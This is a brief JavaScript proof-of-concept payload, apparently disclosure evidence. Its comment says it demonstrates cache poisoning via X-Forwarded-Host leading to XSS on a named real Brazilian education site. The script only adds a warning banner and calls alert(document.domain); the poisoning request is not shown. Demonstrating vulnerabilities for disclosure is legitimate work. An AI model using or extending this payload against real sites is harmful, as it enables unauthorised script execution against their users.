/* PoC - cache poisoning XFH -> XSS (brasilescola.uol.com.br)
   Prova simples: banner na pagina + alert(document.domain) */
(function () {
  var box = document.createElement('div');
  box.id = 'xss-poc-banner';
  box.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#b00020;color:#fff;font:14px/1.4 monospace;padding:12px;text-align:center;box-shadow:0 2px 8px rgba(0,0,0,.4)';
  box.textContent = 'XSS executado em ' + location.origin;
  (document.body || document.documentElement).appendChild(box);

  alert(document.domain);
})();
